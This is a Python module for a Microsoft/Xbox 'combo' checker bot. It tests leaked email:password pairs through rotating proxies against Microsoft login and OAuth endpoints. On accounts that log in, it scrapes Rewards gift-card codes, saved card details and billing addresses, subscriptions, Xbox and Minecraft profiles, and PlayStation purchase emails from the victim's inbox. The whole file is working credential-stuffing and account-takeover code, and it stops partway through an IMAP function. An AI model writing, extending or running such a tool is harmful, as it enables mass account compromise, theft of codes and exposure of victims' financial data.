"""AkazaChecker — Microsoft / Xbox combo validator with capture pipeline.

Lifted from the monolithic ``bot.py`` (Section 6) and re-homed here as a
service module.  The implementation integrates the flux.py XBOX RPS
flow, the p7.py / hit.py Outlook OAuth login, and the meow_LINUX.py
profile/capture endpoints.

Public surface
--------------
* :class:`AkazaChecker` — synchronous-friendly checker.  Construct one
  per attempt (per-(line, proxy) combination) so the underlying
  ``requests.Session`` is fresh.
* :func:`AkazaChecker.format_proxy` — normalise raw proxy strings.
* :data:`bot_executor` — the ``ThreadPoolExecutor`` the async caller
  hands blocking work off to.

Nothing inside this file imports from the bot's handler / queue layers
— it remains a pure leaf service so it can be reused from a CLI.
"""

from __future__ import annotations

import asyncio
import email as email_lib
import imaplib
import json
import logging
import re
import socket
import time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import quote, unquote, urlparse, parse_qs

import requests
import urllib3
from bs4 import BeautifulSoup

from .. import config

try:
    from curl_cffi import requests as cffi_requests  # type: ignore
    CURL_CFFI_AVAILABLE = True
except ImportError:  # pragma: no cover
    CURL_CFFI_AVAILABLE = False

urllib3.disable_warnings()
logger = logging.getLogger(__name__)

SFTAG_URL = config.SFTAG_URL

# Shared blocking-work pool.  Sized large because individual checks make
# multiple HTTP calls and we want to let proxies fan out.
bot_executor = ThreadPoolExecutor(max_workers=config.MAX_EXECUTOR_WORKERS)


class AkazaChecker:
    def __init__(self, proxy=None):
        self.session = requests.Session()
        self.session.verify = False
        if proxy:
            # If it's already a full proxy string like http://..., use it directly
            # Otherwise format it
            if proxy.startswith(('http://', 'https://', 'socks')):
                p = proxy
            else:
                p = self.format_proxy(proxy)
                
            self.session.proxies = {'http': p, 'https': p}
            # For rotating proxies like DataImpulse, we must ensure Connection: close
            # to force a new IP on every request if they do IP rotation per connection
            self.session.headers.update({'Connection': 'close'})
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0'
        })
    def format_proxy(self, proxy_str):
        if not proxy_str:
            return None
        proxy_str = proxy_str.strip()
        

        # If already a full URL, return as is
        if proxy_str.startswith(('http://', 'https://', 'socks4://', 'socks5://')):
            return proxy_str
            
        # Handle host:port:user:pass or user:pass:host:port (allowing colons in password)
        p = proxy_str.split(':')
        if len(p) >= 4 and not any(c in proxy_str for c in ("/", "@")):
            if p[1].isdigit(): 
                host, port = p[0], p[1]
                user = p[2]
                password = ":".join(p[3:])
            else: 
                user = p[0]
                host, port = p[-2], p[-1]
                password = ":".join(p[1:-2])
            try:
                import urllib.parse
                user_enc = urllib.parse.quote(user, safe="")
                pass_enc = urllib.parse.quote(password, safe="")
                return f'http://{user_enc}:{pass_enc}@{host}:{port}'
            except Exception:
                return f'http://{user}:{password}@{host}:{port}'
        
        if '@' in proxy_str and ':' in proxy_str:
            return f'http://{proxy_str}'
            
        if len(p) == 2 and p[1].isdigit():
            return f'http://{p[0]}:{p[1]}'
            
        return proxy_str

    # ── XBOX RPS LOGIN ─────────────────────────────────────────────────────
    def get_sftag_params(self):
        """Fetch SFTAG params. If proxy blocks the HTTPS tunnel to login.live.com
        (BrightData datacenter zones block Microsoft), fall back to direct connection."""
        proxies = dict(self.session.proxies) if self.session.proxies else {}
        proxy_url = proxies.get('https') or proxies.get('http') or None

        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9'
        }

        def _parse(text):
            ppft_m = (re.search(r'value=\\\\\\"(.+?)\\\\\\"', text, re.S) or
                      re.search(r'value=\\\"(.+?)\\\"', text, re.S) or
                      re.search(r'value="(.+?)"', text, re.S) or
                      re.search(r"sFTTag:'(.+?)'", text, re.S) or
                      re.search(r'sFTTag:"(.+?)"', text, re.S) or
                      re.search(r'name="PPFT".*?value="(.+?)"', text, re.S) or
                      re.search(r'name=\\"PPFT\\" id=\\"i0327\\" value=\\"([^"]+)"', text, re.S))
            if ppft_m:
                ppft = ppft_m.group(1)
                up_m = (re.search(r'"urlPost":"(.+?)"', text, re.S) or
                        re.search(r"urlPost:'(.+?)'", text, re.S) or
                        re.search(r'urlPost:"(.+?)"', text, re.S) or
                        re.search(r'<form.*?action="(.+?)"', text, re.S))
                if up_m:
                    return up_m.group(1).replace('&amp;', '&').replace('\\/', '/'), ppft
            if '"urlPost":"' in text and 'name="PPFT"' in text:
                up_raw = text.split('"urlPost":"')[1].split('"')[0].replace('\\/', '/')
                ppft_raw = ""
                if 'name=\\"PPFT\\" id=\\"i0327\\" value=\\"' in text:
                    ppft_raw = text.split('name=\\"PPFT\\" id=\\"i0327\\" value=\\"')[1].split('\\"')[0]
                elif 'name="PPFT" id="i0327" value="' in text:
                    ppft_raw = text.split('name="PPFT" id="i0327" value="')[1].split('"')[0]
                if up_raw and ppft_raw:
                    return up_raw, ppft_raw
            return None, None

        def _fetch(use_proxy):
            px = {'https': proxy_url, 'http': proxy_url} if (use_proxy and proxy_url) else None
            try:
                if CURL_CFFI_AVAILABLE:
                    r = cffi_requests.get(SFTAG_URL, headers=headers, timeout=20,
                                          proxies=px, impersonate='chrome120', verify=False)
                elif px:
                    r = requests.get(SFTAG_URL, headers=headers, timeout=20, proxies=px, verify=False)
                else:
                    r = requests.get(SFTAG_URL, headers=headers, timeout=20, verify=False)
                return r, None
            except Exception as e:
                return None, e

        for attempt in range(3):
            r, err = _fetch(use_proxy=bool(proxy_url))
            if err or (r and r.status_code == 403):
                err_str = str(err).lower() if err else ""
                is_blocked = err and ('proxy' in err_str or 'tunnel' in err_str or '403' in err_str or 'connect' in err_str)
                if is_blocked or (r and r.status_code == 403):
                    logger.info(f"Proxy blocked login.live.com, retrying direct...")
                    r, err = _fetch(use_proxy=False)
            if err:
                time.sleep(0.5)
                continue
            if r.status_code in (407, 429):
                time.sleep(1)
                continue
            if r.status_code >= 500:
                time.sleep(1)
                continue
            up, ppft = _parse(r.text)
            if up and ppft:
                return up, ppft
        return None, None

    def do_login(self, email, password, urlPost, ppft):
        data = {'login': email, 'loginfmt': email, 'passwd': password, 'PPFT': ppft}
        headers = {'Content-Type': 'application/x-www-form-urlencoded',
                   'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
                   'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
                   'Connection': 'close'}
        
        def _post(use_proxy):
            try:
                if use_proxy:
                    r = self.session.post(urlPost, data=data, headers=headers, allow_redirects=True, timeout=15, verify=False)
                else:
                    if CURL_CFFI_AVAILABLE:
                        r = cffi_requests.post(urlPost, data=data, headers=headers, allow_redirects=True,
                                               timeout=15, impersonate='chrome120', verify=False)
                    else:
                        r = requests.post(urlPost, data=data, headers=headers, allow_redirects=True, timeout=15, verify=False)
                return r, None
            except Exception as e:
                return None, e

        for attempt in range(3):
            r, err = _post(use_proxy=bool(self.session.proxies))
            if err:
                err_str = str(err).lower()
                if 'proxy' in err_str or 'tunnel' in err_str or '403' in err_str or 'connect' in err_str:
                    r, err = _post(use_proxy=False)
            if err:
                logger.debug(f"do_login error: {err}")
                return ('PROXY_DEAD', None)
            if r.status_code == 403 and self.session.proxies:
                r, err = _post(use_proxy=False)
                if err:
                    return ('PROXY_DEAD', None)
            if '#' in r.url and r.url != SFTAG_URL:
                tk = parse_qs(urlparse(r.url).fragment).get('access_token', [None])[0]
                if tk and tk != 'None': return ('TOKEN', tk)
            elif 'cancel?mkt=' in r.text:
                try:
                    ipt = re.search(r'name="ipt".*?value="(.+?)"', r.text).group(1)
                    pprid = re.search(r'name="pprid".*?value="(.+?)"', r.text).group(1)
                    uaid = re.search(r'name="uaid".*?value="(.+?)"', r.text).group(1)
                    act = re.search(r'id="fmHF".*?action="(.+?)"', r.text).group(1)
                    r2 = self.session.post(act, data={'ipt': ipt, 'pprid': pprid, 'uaid': uaid}, allow_redirects=True, timeout=10, verify=False)
                    ru = re.search(r'"recoveryCancel":{"returnUrl":"(.+?)"', r2.text).group(1)
                    r3 = self.session.get(ru, allow_redirects=True, timeout=10, verify=False)
                    tk = parse_qs(urlparse(r3.url).fragment).get('access_token', [None])[0]
                    if tk and tk != 'None': return ('TOKEN', tk)
                except: pass
            if any(v in r.text for v in ['recover?mkt', 'identity/confirm', 'Email/Confirm', '/Abuse?mkt=', 'help us protect']):
                return ('2FA', None)
            if any(v in r.text.lower() for v in ['password is incorrect', "account doesn't exist"]):
                return ('BAD', None)
            if 'too many times' in r.text.lower() or r.status_code in (403, 429, 407):
                return ('PROXY_DEAD', None)
            break
        return ('ERROR', None)
    def handle_fmhf(self, resp):
        for _ in range(5):
            if 'fmHF' not in resp.text: break
            soup = BeautifulSoup(resp.text, 'html.parser')
            form = soup.find('form', id='fmHF')
            if not form: break
            data = {i.get('name'): i.get('value', '') for i in form.find_all('input') if i.get('name')}
            action = form.get('action', '')
            if action.startswith('/'): action = 'https://login.live.com' + action
            try: resp = self.session.post(action, data=data, verify=False, timeout=10)
            except: break
        return resp
    # ── OUTLOOK OAUTH2 LOGIN (p7.py / hit.py exact) ────────────────────────
    def _outlook_login(self, email, password):
        """Login via Outlook OAuth2 — returns (access_token, cid) or (None, None)"""
        try:
            # IDP check (p7.py step 1)
            r1 = self.session.get(
                f"https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress={email}",
                headers={"User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)",
                         "Host": "odc.officeapps.live.com", "Connection": "Keep-Alive", "Accept-Encoding": "gzip"},
                timeout=10, verify=False)
            if any(x in r1.text for x in ["Neither", "Both", "Placeholder", "OrgId"]) or "MSAccount" not in r1.text:
                return None, None
            time.sleep(0.3)
            # OAuth2 authorize page (p7.py step 2)
            auth_url = ("https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize"
                        "?client_info=1&haschrome=1"
                        f"&login_hint={quote(email)}"
                        "&mkt=en&response_type=code"
                        "&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
                        "&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
                        "&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D")
            r2 = self.session.get(auth_url,
                                  headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                                           "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
                                  timeout=15, verify=False)
            # Parse urlPost and PPFT (p7.py combined methods)
            um = re.search(r'"urlPost":"([^"]+)"', r2.text)
            if not um:
                # fallback raw split
                if '"urlPost":"' in r2.text:
                    um_raw = r2.text.split('"urlPost":"')[1].split('"')[0]
                    post_url = um_raw.replace('\\/', '/')
                else:
                    return None, None
            else:
                post_url = um.group(1).replace('\\/', '/')
            # PPFT: try multiple patterns (p7.py)
            ppft = None
            for ppft_pat in [
                r'name=\\"PPFT\\" id=\\"i0327\\" value=\\"([^"]+)\\"',
                r'name="PPFT" id="i0327" value="([^"]+)"',
                r'"sFTTag":".*?value=\\"([^"]+)\\"',
                r'name="PPFT".*?value="([^"]+)"',
            ]:
                m = re.search(ppft_pat, r2.text)
                if m: ppft = m.group(1); break
            if not ppft: return None, None
            # Submit credentials (p7.py step 3)
            login_data = (f"i13=1&login={quote(email)}&loginfmt={quote(email)}&type=11&LoginOptions=1"
                          f"&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={quote(password)}"
                          f"&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx="
                          f"&hpgrequestid=&PPFT={ppft}&PPSX=PassportR&NewUser=1&FoundMSAs="
                          f"&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0"
                          f"&isRecoveryAttemptPost=0&i19=9960")
            r3 = self.session.post(post_url, data=login_data,
                                   headers={"Content-Type": "application/x-www-form-urlencoded",
                                            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                                            "Origin": "https://login.live.com"},
                                   allow_redirects=False, timeout=15, verify=False)
            resp_low = r3.text.lower()
            if any(x in resp_low for x in ["account or password is incorrect", "password is incorrect", "doesn't exist"]):
                return None, None
            if any(x in r3.text for x in ["identity/confirm", "Consent", "/Abuse", "help us protect", "recover?mkt", "account has been locked", "proof/verify", "Acknowledge", "security challenge"]):
                # Signal 2FA/Secure/Locked to avoid marking as BAD
                return "2FA", None
            if any(x in resp_low for x in ["too many times", "temporary problem", "try again later"]) or r3.status_code in (403, 407, 429):
                return "RETRY", None
            # Extract auth code
            loc = r3.headers.get("Location", "")
            cm = re.search(r'code=([^&"\']+)', loc)
            if not cm:
                cm = re.search(r'code=([^&"\']+)', r3.text)
            if not cm: return None, None
            cid = ""
            for ck in self.session.cookies:
                if ck.name == "MSPCID": cid = ck.value.upper(); break
            if not cid: cid = self.session.cookies.get("MSPCID", "").upper()
            # Token exchange (p7.py step 4)
            token_data = {
                "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
                "grant_type": "authorization_code",
                "code": cm.group(1),
                "scope": "profile openid offline_access https://outlook.office.com/M365.Access",
                "client_info": "1"
            }
            r4 = self.session.post("https://login.microsoftonline.com/consumers/oauth2/v2.0/token",
                                   data=token_data,
                                   headers={"Content-Type": "application/x-www-form-urlencoded"},
                                   timeout=15, verify=False)
            if r4.status_code != 200 or "access_token" not in r4.text: return None, None
            tok = r4.json().get("access_token")
            return (tok, cid) if tok else (None, None)
        except requests.exceptions.RequestException as e:
            logger.debug(f"Outlook login network error {email}: {e}")
            return "RETRY", None
        except Exception as e:
            logger.debug(f"Outlook login error {email}: {e}")
            return None, None
    # ── REWARDS POINTS (Optimized: Method 1, 2, 3) ──────────────────────────
    def get_rewards_points(self):
        """Optimized points fetching with session establishment"""
        try:
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
                "Referer": "https://rewards.bing.com/"
            }
            # Step 0: Establish rewards session (fmHF handle)
            try:
                r_init = self.session.get("https://rewards.bing.com", headers=headers, timeout=10, verify=False)
                self.handle_fmhf(r_init)
            except: pass
            # Method 1: Primary Bing API
            try:
                r = self.session.get("https://rewards.bing.com/api/getuserinfo", headers=headers, timeout=8, verify=False)
                if r.status_code == 200:
                    data = r.json()
                    pts = data.get('availablePoints') or data.get('dashboard', {}).get('userStatus', {}).get('availablePoints')
                    if pts is not None: return int(pts)
            except: pass
            # Method 2: Flyout API
            try:
                r = self.session.get("https://www.bing.com/rewardsapp/flyoutHub?format=json", headers=headers, timeout=8, verify=False)
                if r.status_code == 200:
                    data = r.json()
                    if 'userInfo' in data and 'balance' in data['userInfo']: return int(data['userInfo']['balance'])
            except: pass
            # Method 3: Page scraping
            try:
                r = self.session.get("https://rewards.bing.com", headers=headers, timeout=10, verify=False)
                if r.status_code == 200:
                    match = re.search(r'"availablePoints"\s*:\s*(\d+)', r.text)
                    if match:
                        points = int(match.group(1))
                        if 0 <= points <= 500000: return points
            except: pass
        except: pass
        return 0
    # ── REDEMPTION CODES (flux.py full logic) ──────────────────────────────
    def get_redemption_codes(self):
        codes = []
        try:
            r = self.handle_fmhf(self.session.get('https://rewards.bing.com/redeem/orderhistory',
                                                   headers={'Referer': 'https://rewards.bing.com/'}, timeout=12, verify=False))
            soup = BeautifulSoup(r.text, 'html.parser')
            vt_input = soup.find('input', attrs={'name': '__RequestVerificationToken'})
            vt = vt_input.get('value', '') if vt_input else ''
            table = soup.find('table', class_='table')
            rows = []
            if table and table.find('tbody'): rows = table.find('tbody').find_all('tr')
            elif table: rows = table.find_all('tr')
            for row in rows:
                cells = row.find_all(['td', 'th'])
                if len(cells) < 3: continue
                title = cells[2].get_text(strip=True)
                date  = cells[1].get_text(strip=True)
                cat   = self.detect_category(title, row.get_text(strip=True))
                btn   = row.find('button', id=lambda x: x and x.startswith('OrderDetails_'))
                if btn:
                    act = btn.get('data-actionurl', '').replace('&amp;', '&')
                    if act.startswith('/'): act = 'https://rewards.bing.com' + act
                    try:
                        cr = self.session.post(act, data={'__RequestVerificationToken': vt},
                                               headers={'X-Requested-With': 'XMLHttpRequest',
                                                        'Content-Type': 'application/x-www-form-urlencoded'},
                                               timeout=12, verify=False).text
                    except: continue
                    csoup  = BeautifulSoup(cr, 'html.parser')
                    code_v = None
                    # a. resendSuccess tango div
                    rs = csoup.find('div', class_='resendSuccess')
                    if rs:
                        tk_divs = rs.find_all('div', class_=re.compile(r'tango-credential-key', re.I))
                        tv_divs = rs.find_all('div', class_=re.compile(r'tango-credential-value', re.I))
                        for k, v in zip(tk_divs, tv_divs):
                            kt = k.get_text(strip=True).upper()
                            if 'CODE' in kt or 'PIN' in kt:
                                cv = v.get_text(strip=True)
                                if cv and '*' not in cv: code_v = cv; break
                    # b. Multi-pattern code extraction
                    if not code_v:
                        for pat in CODE_PATTERNS:
                            m = re.search(pat, cr)
                            if m and '*' not in m.group() and m.group().upper() not in EXCLUDE_WORDS:
                                code_v = m.group(); break
                    # c. PIN:/CODE: label
                    if not code_v:
                        m = re.search(r'(?:PIN|CODE)\s*:\s*([A-Z0-9]{4}[A-Z0-9\-]{8,})', cr, re.I)
                        if m and '*' not in m.group(1): code_v = m.group(1)
                    # d. Clipboard button
                    if not code_v:
                        for cb in csoup.find_all('button', attrs={'data-clipboard-text': True}):
                            val = cb.get('data-clipboard-text', '').strip()
                            if val and len(val) >= 12 and '*' not in val: code_v = val; break
                    # e. pre/code tags
                    if not code_v:
                        for tag in csoup.find_all(['pre', 'code']):
                            txt = tag.get_text(strip=True)
                            for pat in CODE_PATTERNS:
                                if re.fullmatch(pat, txt) and '*' not in txt: code_v = txt; break
                            if code_v: break
                    # Redemption URL
                    ru = ''
                    for rp in [r"""<a[^>]*href=['"]([^'"]+)['"][^>]*>\s*Redemption URL\s*</a>""",
                                r'href="([^"]*redeem[^"]*)"', r'href="([^"]*claim[^"]*)"',
                                r'Redemption URL[:\s]+(https?://[^\s<>"]+)']:
                        rm = re.search(rp, cr, re.IGNORECASE)
                        if rm: ru = rm.group(1).strip(); break
                    if code_v:
                        codes.append({'code': code_v, 'category': cat, 'title': title, 'redemption_url': ru, 'date': date})
                else:
                    # No button — direct cell text
                    code_text = cells[3].get_text(strip=True) if len(cells) > 3 else cells[2].get_text(strip=True)
                    for pat in CODE_PATTERNS:
                        m = re.search(pat, code_text)
                        if m and '*' not in m.group() and m.group().upper() not in EXCLUDE_WORDS:
                            codes.append({'code': m.group(), 'category': cat, 'title': title, 'redemption_url': '', 'date': date}); break
        except Exception as e:
            logger.debug(f"get_redemption_codes error: {e}")
        return codes
    def detect_category(self, title, row_text=''):
        t = (title + ' ' + row_text).lower()
        if 'overwatch' in t: return 'Overwatch'
        if 'sea of thieves' in t or 'ancient coins' in t: return 'Sea of Thieves'
        if 'roblox' in t or 'robux' in t: return 'Roblox'
        if 'league' in t or 'riot' in t or ' lol ' in t: return 'League of Legends'
        if 'game pass' in t or 'gamepass' in t: return 'Game Pass'
        if 'minecraft' in t or 'minecoins' in t: return 'Minecraft'
        if any(x in t for x in ['gift card', 'giftcard', 'amazon', 'xbox', 'nintendo', 'playstation',
                                 'starbucks', 'walmart', 'subway', 'doordash', 'uber', 'target', 'spotify']): return 'Gift Card'
        if 'steam' in t: return 'Steam Gift Card'
        return 'Unknown'
    # ── MICROSOFT SUBSCRIPTIONS (hit.py enhanced) ──────────────────────────
    def get_microsoft_subs(self):
        try:
            uid = str(uuid.uuid4()).replace('-', '')[:16]
            u = (f"https://login.live.com/oauth20_authorize.srf?client_id=000000000004773A"
                 f"&response_type=token&scope=PIFD.Read+PIFD.Create+PIFD.Update+PIFD.Delete"
                 f"&redirect_uri=https%3A%2F%2Faccount.microsoft.com%2Fauth%2Fcomplete-silent-delegate-auth"
                 f"&state={quote(json.dumps({'userId': uid, 'scopeSet': 'pidl'}))}&prompt=none")
            r = self.session.get(u, headers={"Referer": "https://account.microsoft.com/"}, timeout=12, verify=False)
            tk_m = re.search(r'access_token=([^&\s"\' ]+)', r.text + " " + r.url)
            if not tk_m: return {"status": "FREE", "subs": [], "balance": "", "card": "", "card_type": "", "last4": ""}
            tk = unquote(tk_m.group(1))
            h = {"Authorization": f'MSADELEGATE1.0="{tk}"', "ms-cV": str(uuid.uuid4()),
                 "Origin": "https://account.microsoft.com", "Referer": "https://account.microsoft.com/"}
            bal_raw = self.session.get("https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentInstrumentsEx?status=active,removed&language=en-US",
                                       headers=h, timeout=10, verify=False).text
            bal_m    = re.search(r'"balance"\s*:\s*([0-9.]+)', bal_raw)
            card_m   = re.search(r'"paymentMethodFamily"\s*:\s*"credit_card".*?"name"\s*:\s*"([^"]+)"', bal_raw, re.S)
            ctype_m  = re.search(r'"paymentMethodType"\s*:\s*"([^"]+)"', bal_raw)
            last4_m  = re.search(r'"lastFourDigits"\s*:\s*"([^"]+)"', bal_raw)
            expiry_m = re.search(r'"expiryDate"\s*:\s*"([^"]+)"', bal_raw)
            billing_m= re.search(r'"address1"\s*:\s*"([^"]+)"', bal_raw)
            country_m= re.search(r'"countryOrRegion"\s*:\s*"([^"]+)"', bal_raw)
            rt = self.session.get("https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentTransactions",
                                  headers=h, timeout=10, verify=False).text
            subs = []
            sub_keys = {'Xbox Game Pass Ultimate': 'GAME PASS ULTIMATE', 'PC Game Pass': 'PC GAME PASS',
                        'Xbox Game Pass': 'GAME PASS', 'EA Play': 'EA PLAY', 'Xbox Live Gold': 'XBOX LIVE GOLD',
                        'Microsoft 365 Family': 'M365 FAMILY', 'Microsoft 365 Personal': 'M365 PERSONAL',
                        'Office 365': 'OFFICE 365', 'OneDrive': 'ONEDRIVE'}
            for k, disp in sub_keys.items():
                if k in rt:
                    si = {'name': disp, 'is_expired': False}
                    rd_m = re.search(rf'"{re.escape(k)}".*?"nextRenewalDate"\s*:\s*"([^T"]+)', rt, re.S)
                    if rd_m:
                        si['renewal_date'] = rd_m.group(1)
                        try:
                            rem = (datetime.fromisoformat(rd_m.group(1)) - datetime.now()).days
                            si['days_remaining'] = rem
                            if rem < 0: si['is_expired'] = True
                        except: pass
                    ar_m = re.search(r'"autoRenew"\s*:\s*(true|false)', rt)
                    if ar_m: si['auto_renew'] = 'YES' if ar_m.group(1) == 'true' else 'NO'
                    amt_m = re.search(r'"totalAmount"\s*:\s*([0-9.]+)', rt)
                    if amt_m: si['amount'] = amt_m.group(1)
                    cur_m = re.search(r'"currency"\s*:\s*"([^"]+)"', rt)
                    if cur_m: si['currency'] = cur_m.group(1)
                    subs.append(si)
            card_info = {
                "card": card_m.group(1) if card_m else "",
                "card_type": ctype_m.group(1) if ctype_m else "",
                "last4": last4_m.group(1) if last4_m else "",
                "expiry": expiry_m.group(1) if expiry_m else "",
                "billing_addr": billing_m.group(1) if billing_m else "",
                "billing_country": country_m.group(1) if country_m else "",
            }
            return {"status": "PREMIUM" if subs else "FREE", "subs": subs,
                    "balance": "$" + bal_m.group(1) if bal_m else "", **card_info}
        except: return {"status": "FREE", "subs": [], "balance": "", "card": "", "card_type": "", "last4": ""}
    # ── PROFILE (using Outlook token) ──────────────────────────────────────
    def get_profile(self, tk, cid):
        try:
            h = {'Authorization': f'Bearer {tk}', 'X-AnchorMailbox': f'CID:{cid}',
                 'User-Agent': 'Outlook-Android/2.0'}
            r = self.session.get('https://substrate.office.com/profileb2/v2.0/me/V1Profile',
                                 headers=h, timeout=12, verify=False)
            if r.status_code == 200:
                d = r.json()
                name = d.get('displayName', '') or d.get('names', [{}])[0].get('displayName', 'N/A')
                country = (d.get('geography', {}).get('country') or
                           d.get('location', {}).get('country') or 'N/A')
                return name or 'N/A', country
        except: pass
        return 'N/A', 'N/A'
    # ── XBOX PROFILE (Gamertag, Gamerscore, Tier) ──────────────────────────
    def get_xbox_profile(self, xbox_tk):
        """Fetch Xbox Profile details using XSTS token"""
        try:
            if not xbox_tk: return {"gt": "N/A", "score": 0, "tier": "N/A"}
            h = {
                "x-xbl-contract-version": "2",
                "Authorization": f"XBL3.0 x={xbox_tk['user_hash']};{xbox_tk['token']}",
                "Accept-Language": "en-US",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
            }
            # Need to get XSTS for profile scope first? Usually xbox_token is already XSTS if produced by do_login
            # do_login returns {'token': token, 'user_hash': uh, 'raw': data}
            
            # Using the Users/Me endpoint
            r = self.session.get("https://profile.xboxlive.com/users/me/profile/settings?settings=Gamertag,Gamerscore,AccountTier", 
                                 headers=h, timeout=10, verify=False)
            if r.status_code == 200:
                data = r.json()
                profile = data.get('profileUsers', [{}])[0]
                settings = {s['id']: s['value'] for s in profile.get('settings', [])}
                return {
                    "gt": settings.get('Gamertag', 'N/A'),
                    "score": settings.get('Gamerscore', '0'),
                    "tier": settings.get('AccountTier', 'N/A')
                }
        except: pass
        return {"gt": "N/A", "score": 0, "tier": "N/A"}
    # ── MINECRAFT (Xbox Live → XSTS → MC API) ─────────────────────────────
    def get_minecraft_enhanced(self, xbox_tk):
        try:
            r1 = self.session.post("https://user.auth.xboxlive.com/user/authenticate",
                                   json={"Properties": {"AuthMethod": "RPS", "SiteName": "user.auth.xboxlive.com",
                                                         "RpsTicket": f"d={xbox_tk}"},
                                         "RelyingParty": "http://auth.xboxlive.com", "TokenType": "JWT"},
                                   timeout=10, verify=False).json()
            xbl_tk = r1['Token']
            uhs    = r1['DisplayClaims']['xui'][0]['uhs']
            r2 = self.session.post("https://xsts.auth.xboxlive.com/xsts/authorize",
                                   json={"Properties": {"SandboxId": "RETAIL", "UserTokens": [xbl_tk]},
                                         "RelyingParty": "rp://api.minecraftservices.com/", "TokenType": "JWT"},
                                   timeout=10, verify=False).json()
            if 'XErr' in str(r2): return {"owned": False}
            xsts_tk = r2['Token']
            r3 = self.session.post("https://api.minecraftservices.com/authentication/login_with_xbox",
                                   json={"identityToken": f"XBL3.0 x={uhs};{xsts_tk}"},
                                   timeout=10, verify=False).json()
            mc_tk = r3['access_token']
            r4 = self.session.get("https://api.minecraftservices.com/minecraft/profile",
                                  headers={"Authorization": f"Bearer {mc_tk}"}, timeout=10, verify=False)
            if r4.status_code == 200:
                d = r4.json()
                return {"owned": True, "username": d.get('name', '?'),
                        "uuid": d.get('id', ''),
                        "capes": [c.get('alias', '') for c in d.get('capes', []) if c.get('alias')]}
        except: pass
        return {"owned": False}
    # ── PSN FULL CAPTURE (txn-email.playstation.com exact domain) ──────────
    def check_psn(self, tk, cid):
        try:
            h = {'Authorization': f'Bearer {tk}', 'X-AnchorMailbox': f'CID:{cid}',
                 'Content-Type': 'application/json', 'User-Agent': 'Outlook-Android/2.0'}
            # Use txn-email.playstation.com exact sender domain – NOT generic keyword
            p = {"Cvid": str(uuid.uuid4()), "Scenario": {"Name": "owa.react"},
                 "EntityRequests": [{"EntityType": "Conversation", "ContentSources": ["Exchange"],
                                     "Query": {"QueryString": 'from:"reply@txn-email.playstation.com" OR from:"email02.account.sony.com" "Order Number"'},
                                     "Size": 50,
                                     "Sort": [{"Field": "Time", "SortDirection": "Desc"}]}]}
            r = self.session.post("https://outlook.live.com/search/api/v2/query",
                                  json=p, headers=h, timeout=12, verify=False).json()
            rset = r['EntitySets'][0]['ResultSets'][0]
            total = rset.get('Total', 0)
            purchases, ps_plus, order_ids, total_spent = [], False, [], 0.0
            if total > 0:
                for hit in rset.get('Results', [])[:20]:
                    subj = hit.get('Subject', '')
                    prev = hit.get('Preview', '')
                    full = subj + ' ' + prev
                    # Detect PS Plus
                    if any(x in full.lower() for x in ['playstation plus', 'ps plus', 'ps+']): ps_plus = True
                    # Extract purchase title
                    for pat in [
                        r'(?:Thank you for|You(?:\'ve| have) (?:purchased|bought))\s+(.{5,70}?)(?:\.|$|\n)',
                        r'Order.*?:\s*(.{5,60}?)(?:\.|\n|$)',
                        r'Content:\s*(.{3,60}?)(?:\n|$)',
                    ]:
                        m = re.search(pat, full, re.I)
                        if m:
                            title = re.sub(r'\s+', ' ', m.group(1).strip())
                            if 5 < len(title) < 100 and title not in purchases:
                                purchases.append(title)
                            break
                    # Extract order #
                    om = re.search(r'Order\s*(?:Number|#|ID)[:\s]*([A-Z0-9]{6,20})', full, re.I)
                    if om and om.group(1) not in order_ids: order_ids.append(om.group(1))
                    # Extract price
                    pm = re.search(r'(?:Total|Amount|Charged)[:\s]*[\$€£¥]\s*([\d.,]+)', full, re.I)
                    if pm:
                        try: total_spent += float(pm.group(1).replace(',', '.'))
                        except: pass
            return {"count": int(total), "items": purchases[:8],
                    "ps_plus": ps_plus, "order_ids": order_ids[:5],
                    "total_spent": round(total_spent, 2) if total_spent > 0 else None}
        except: return {"count": 0, "items": [], "ps_plus": False, "order_ids": [], "total_spent": None}
    # ── IMAP CHECK for non-Outlook domains ─────────────────────────────────
    @staticmethod
    def imap_check(email_addr, password, keywords=None, timeout=8):
